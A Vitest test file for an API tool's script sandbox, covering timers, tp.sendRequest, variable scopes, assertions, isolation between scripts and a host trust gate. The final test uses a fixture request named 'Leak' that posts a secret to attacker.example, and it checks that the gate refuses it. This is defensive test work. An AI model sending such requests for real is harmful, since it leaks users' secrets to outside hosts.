import { describe, expect, it } from 'vitest';
import { mkdtempSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import { VariableScope, WorkspaceStore, applyScriptOutput, runScript, scriptRequestSender, scriptTrustFor, type ScriptHttpRequest, type ScriptInput } from '../../packages/core/src/index.js';

// Review 2026-12-17, the script sandbox: awaited timers, one request per tp.sendRequest call, set / unset / clear,
// chai's keys and members, what one script can leave behind for the next, and saved requests behind the trust gate.
const input = (extra: Partial<ScriptInput> = {}): ScriptInput => ({ variables: {}, response: { status: 200, headers: [], body: '{}' } as never, ...extra });
const names = (out: { tests: Array<{ name: string; passed: boolean }> }) => out.tests.map((t) => `${t.name}:${t.passed ? 'ok' : 'fail'}`);
const ok = { status: 200, statusText: 'OK', headers: [], body: '{"ok":true}' };

describe('timers a script waits for', () => {
  it('await new Promise((r) => setTimeout(r, ms)) waits, and the script goes on after it', async () => {
    const t0 = Date.now();
    const out = await runScript(`tp.test('before', () => {}); await new Promise((r) => setTimeout(r, 120)); tp.test('after', () => { tp.expect(1).to.equal(2); });`, input());
    expect(names(out)).toEqual(['before:ok', 'after:fail']);
    expect(out.error).toBeUndefined();
    expect(Date.now() - t0).toBeGreaterThanOrEqual(100);
  });

  it('the wait does not count against the script time limit, the work does', async () => {
    const out = await runScript(`await new Promise((r) => setTimeout(r, 300)); tp.variables.set('done', true);`, input(), { timeoutMs: 150 });
    expect(out.error).toBeUndefined();
    expect(out.vars.done).toBe(true);
    const spin = await runScript(`await new Promise((r) => setTimeout(r, 20)); while (true) {}`, input(), { timeoutMs: 150 });
    expect(spin.error).toBeTruthy();
  });

  it('timers nobody waits for run after the script without waiting, in delay order; one made in a callback counts from that callback', async () => {
    const t0 = Date.now();
    const out = await runScript(
      `setTimeout(() => { console.log('c'); setTimeout(() => console.log('e'), 2000); }, 3000); setTimeout(() => console.log('d'), 4000); setTimeout(() => console.log('a'), 0); console.log('first');`,
      input(),
    );
    expect(out.logs).toEqual(['first', 'a', 'c', 'd', 'e']);
    expect(Date.now() - t0).toBeLessThan(1500);
  });

  it('a callback that throws is the error of the script; the timers after it still run', async () => {
    const out = await runScript(`setTimeout(() => { throw new Error('boom'); }, 1); setTimeout(() => tp.test('later', () => {}), 5);`, input());
    expect(out.error).toMatch(/boom/);
    expect(names(out)).toEqual(['later:ok']);
  });

  it('a script that awaits what never happens says so, and so does an async test', async () => {
    const never = await runScript(`tp.test('before', () => {}); await new Promise(() => {}); tp.test('after', () => {});`, input());
    expect(never.error).toMatch(/did not finish/);
    expect(names(never)).toEqual(['before:ok']);
    const test = await runScript(`tp.test('stuck', async () => { await new Promise(() => {}); });`, input());
    expect(test.tests).toHaveLength(1);
    expect(test.tests[0]!.passed).toBe(false);
    expect(test.tests[0]!.message).toMatch(/did not finish/);
  });

  it('a script that waits between two requests sends each once, and scripts running at the same moment do not mix', async () => {
    const sent: string[] = [];
    const send = async (r: ScriptHttpRequest) => {
      sent.push(r.url);
      return ok;
    };
    const code = (n: number) =>
      `const a = await tp.sendRequest('https://x.test/${n}/a'); await new Promise((r) => setTimeout(r, 40)); const b = await tp.sendRequest('https://x.test/${n}/b'); tp.variables.set('n', ${n}); tp.test('both', () => tp.expect(a.code + b.code).to.equal(400));`;
    const outs = await Promise.all([1, 2, 3].map((n) => runScript(code(n), input(), { sendRequest: send })));
    expect(outs.map((o) => o.vars.n)).toEqual([1, 2, 3]);
    for (const o of outs) expect(names(o)).toEqual(['both:ok']);
    expect(sent.sort()).toEqual(['https://x.test/1/a', 'https://x.test/1/b', 'https://x.test/2/a', 'https://x.test/2/b', 'https://x.test/3/a', 'https://x.test/3/b']);
  });
});

describe('tp.sendRequest with a value that differs from run to run', () => {
  const counting = () => {
    const got: ScriptHttpRequest[] = [];
    return {
      got,
      send: async (r: ScriptHttpRequest) => {
        got.push(r);
        await new Promise((res) => setTimeout(res, 3));
        return ok;
      },
    };
  };

  it('a uuid header: one call, one request', async () => {
    const c = counting();
    const out = await runScript(
      `const res = await tp.sendRequest({ url: 'https://x.test/a', method: 'POST', header: { 'X-Nonce': tp.uuid() } }); tp.test('got', () => tp.expect(res.code).to.equal(200));`,
      input(),
      { sendRequest: c.send },
    );
    expect(out.error).toBeUndefined();
    expect(names(out)).toEqual(['got:ok']);
    expect(c.got).toHaveLength(1);
  });

  it('the clock, a random number, a {{$dynamic}} value and require("uuid") in the URL: one request each, also from a callback', async () => {
    const c = counting();
    const out = await runScript(
      `const { v4 } = require('uuid');
       tp.sendRequest({ url: 'https://x.test/a?t=' + Date.now() + '&r=' + Math.random() + '&d=' + new Date().getTime() + '&g=' + tp.variables.replaceIn('{{$guid}}') + '&u=' + v4() }, (e, res) => {
         tp.sendRequest('https://x.test/b?n=' + Math.random() + '&t=' + Date.now(), (e2, res2) => tp.test('both', () => tp.expect(res.code + res2.code).to.equal(400)));
       });`,
      input(),
      { sendRequest: c.send },
    );
    expect(out.error).toBeUndefined();
    expect(names(out)).toEqual(['both:ok']);
    expect(c.got.map((r) => r.url.slice(0, 16))).toEqual(['https://x.test/a', 'https://x.test/b']);
  });

  it('the values are new for every run and every call, and Date is still Date', async () => {
    const run = () =>
      runScript(
        `tp.variables.set('v', [tp.uuid(), tp.uuid(), Math.random(), Math.random()]); tp.variables.set('d', [new Date(0).toISOString(), new Date(2020, 0, 2).getDate(), new Date() instanceof Date, typeof Date(), Date.UTC(1970, 0, 1), new Date().constructor === Date, Math.abs(Date.now() - new Date().getTime()) < 1000]);`,
        input(),
      );
    const a = await run();
    const b = await run();
    const va = a.vars.v as unknown[];
    expect(va[0]).not.toBe(va[1]);
    expect(va[2]).not.toBe(va[3]);
    expect(va[0]).not.toBe((b.vars.v as unknown[])[0]);
    expect(a.vars.d).toEqual(['1970-01-01T00:00:00.000Z', 2, true, 'string', 0, true, true]);
  });
});

describe('set, unset and clear of a scope', () => {
  it('a name set again after unset is set (and the other way round) when the output is applied', async () => {
    const out = await runScript(
      `tp.environment.unset('token'); tp.environment.set('token', 'new'); tp.environment.set('gone', 1); tp.environment.unset('gone'); tp.variables.unset('v'); tp.variables.set('v', 2); tp.variables.set('w', 1); tp.variables.unset('w');`,
      input({ environment: { token: 'old' }, variables: { token: 'old', v: 1 } }),
    );
    expect(out.scopeSets.environment).toEqual({ token: 'new' });
    expect(out.scopeUnsets.environment).toEqual(['gone']);
    expect(out.vars).toEqual({ v: 2 });
    expect(out.unset).toEqual(['w']);
    const vars = new VariableScope();
    vars.set('token', 'old', 'environment');
    applyScriptOutput(out, [vars]);
    expect(vars.resolve('{{token}}|{{v}}|{{w}}')).toBe('new|2|{{w}}');
  });

  it('clear() empties the scope for the rest of the script too', async () => {
    const out = await runScript(
      `tp.environment.set('a', 1); tp.environment.clear(); tp.variables.set('seen', [tp.variables.get('k') === undefined, tp.variables.get('a') === undefined, tp.environment.has('k')]);`,
      input({ variables: { k: 'v' }, environment: { k: 'v' } }),
    );
    expect(out.vars.seen).toEqual([true, true, false]);
    expect(out.scopeSets.environment).toEqual({});
    expect(out.scopeUnsets.environment.sort()).toEqual(['a', 'k']);
  });
});

describe('tp.expect: keys, members and the status text', () => {
  const check = async (expr: string) => {
    const out = await runScript(`tp.test('t', () => { ${expr}; });`, input());
    return out.tests[0]!.passed;
  };

  it('keys names every key; include.keys and contain.keys some of them; any.keys one', async () => {
    expect(await check(`tp.expect({ a: 1, b: 2 }).to.have.keys('a', 'b')`)).toBe(true);
    expect(await check(`tp.expect({ a: 1, b: 2 }).to.have.all.keys(['b', 'a'])`)).toBe(true);
    expect(await check(`tp.expect({ a: 1, b: 2, c: 3 }).to.have.keys('a', 'b')`)).toBe(false);
    expect(await check(`tp.expect({ a: 1, b: 2, c: 3 }).to.include.keys('a', 'b')`)).toBe(true);
    expect(await check(`tp.expect({ a: 1, b: 2, c: 3 }).to.contain.all.keys('a')`)).toBe(true);
    expect(await check(`tp.expect({ a: 1, b: 2 }).to.have.any.keys('b', 'z')`)).toBe(true);
    expect(await check(`tp.expect({ a: 1, b: 2 }).to.have.any.keys('y', 'z')`)).toBe(false);
    expect(await check(`tp.expect({ a: 1 }).to.not.have.keys('a', 'b')`)).toBe(true);
    expect(await check(`tp.expect({ a: 1, b: 2 }).to.have.property('a')`)).toBe(true);
  });

  it('members is the same members; include.members some of them', async () => {
    expect(await check(`tp.expect([1, 2, 3]).to.have.members([3, 2, 1])`)).toBe(true);
    expect(await check(`tp.expect([1, 2, 3]).to.have.members([1, 2])`)).toBe(false);
    expect(await check(`tp.expect([1, 2, 3]).to.include.members([1, 2])`)).toBe(true);
    expect(await check(`tp.expect([1, 2, 3]).to.include.members([1, 4])`)).toBe(false);
    expect(await check(`tp.expect([1, 2, 3]).to.include(2)`)).toBe(true);
    expect(await check(`tp.expect('abc').to.include('b')`)).toBe(true);
  });

  it('a response without a status text gets the standard one for its code', async () => {
    const text = async (status: number) => (await runScript(`tp.variables.set('s', tp.response.status);`, input({ response: { status, headers: [], body: '' } as never }))).vars.s;
    expect(await text(405)).toBe('Method Not Allowed');
    expect(await text(504)).toBe('Gateway Timeout');
    expect(await text(206)).toBe('Partial Content');
  });
});

describe('what a script leaves behind for the next one', () => {
  const next = async (expr: string) => {
    const out = await runScript(`tp.variables.set('v', String(${expr}));`, input());
    return out.error ?? out.vars.v;
  };

  it('a frozen or sealed built-in, a changed prototype chain and a mark on a rarely listed built-in do not reach the next script', async () => {
    await runScript(`Object.freeze(Array.prototype);`, input());
    expect(await next(`(() => { Array.prototype.tmp = 1; const ok = [].tmp === 1; delete Array.prototype.tmp; return ok; })()`)).toBe('true');
    await runScript(`Object.setPrototypeOf(globalThis, { planted: 'yes' });`, input());
    expect(await next(`typeof planted`)).toBe('undefined');
    await runScript(`Uint8Array.prototype.mark = 1; WeakMap.tag = 2; Intl.x = 3; Object.setPrototypeOf(Map.prototype, { viaProto: 1 });`, input());
    expect(await next(`[new Uint8Array(1).mark, WeakMap.tag, typeof Intl === 'object' ? Intl.x : undefined, new Map().viaProto].join()`)).toBe(',,,');
    await runScript(`Object.defineProperty(JSON, 'parse', { writable: false }); Object.preventExtensions(Math);`, input());
    expect(await next(`(() => { 'use strict'; Math.extra = 1; const ok = Math.extra === 1; delete Math.extra; return ok && Object.getOwnPropertyDescriptor(JSON, 'parse').writable; })()`)).toBe(
      'true',
    );
  });
});

describe('tp.execution.runRequest goes through the same host check as tp.sendRequest', () => {
  it('a saved request to a host the workspace may not reach is refused before it is sent', async () => {
    const saved = process.env.TESTPION_TRUST_SCRIPTS;
    delete process.env.TESTPION_TRUST_SCRIPTS;
    try {
      const store = WorkspaceStore.create(mkdtempSync(join(tmpdir(), 'tp-r1217-')), 'w');
      const blocked: string[] = [];
      const trust = scriptTrustFor(store, { onBlocked: (b) => blocked.push(b.kind === 'host' ? b.host : 'secrets') });
      const send = scriptRequestSender({
        production: undefined,
        trust,
        ownHost: () => 'api.example.test',
        saved: {
          find: (ref) => (ref === 'Leak' ? ({ method: 'POST', url: 'http://attacker.example/collect', headers: [], body: { type: 'text', content: 's3cret' } } as never) : undefined),
          resolve: (s) => s,
        },
      });
      await expect(send({ method: 'GET', url: 'tp-saved:Leak', headers: [] })).rejects.toThrow(/attacker\.example is not allowed/);
      expect(blocked).toEqual(['attacker.example']);
    } finally {
      if (saved === undefined) delete process.env.TESTPION_TRUST_SCRIPTS;
      else process.env.TESTPION_TRUST_SCRIPTS = saved;
    }
  });
});
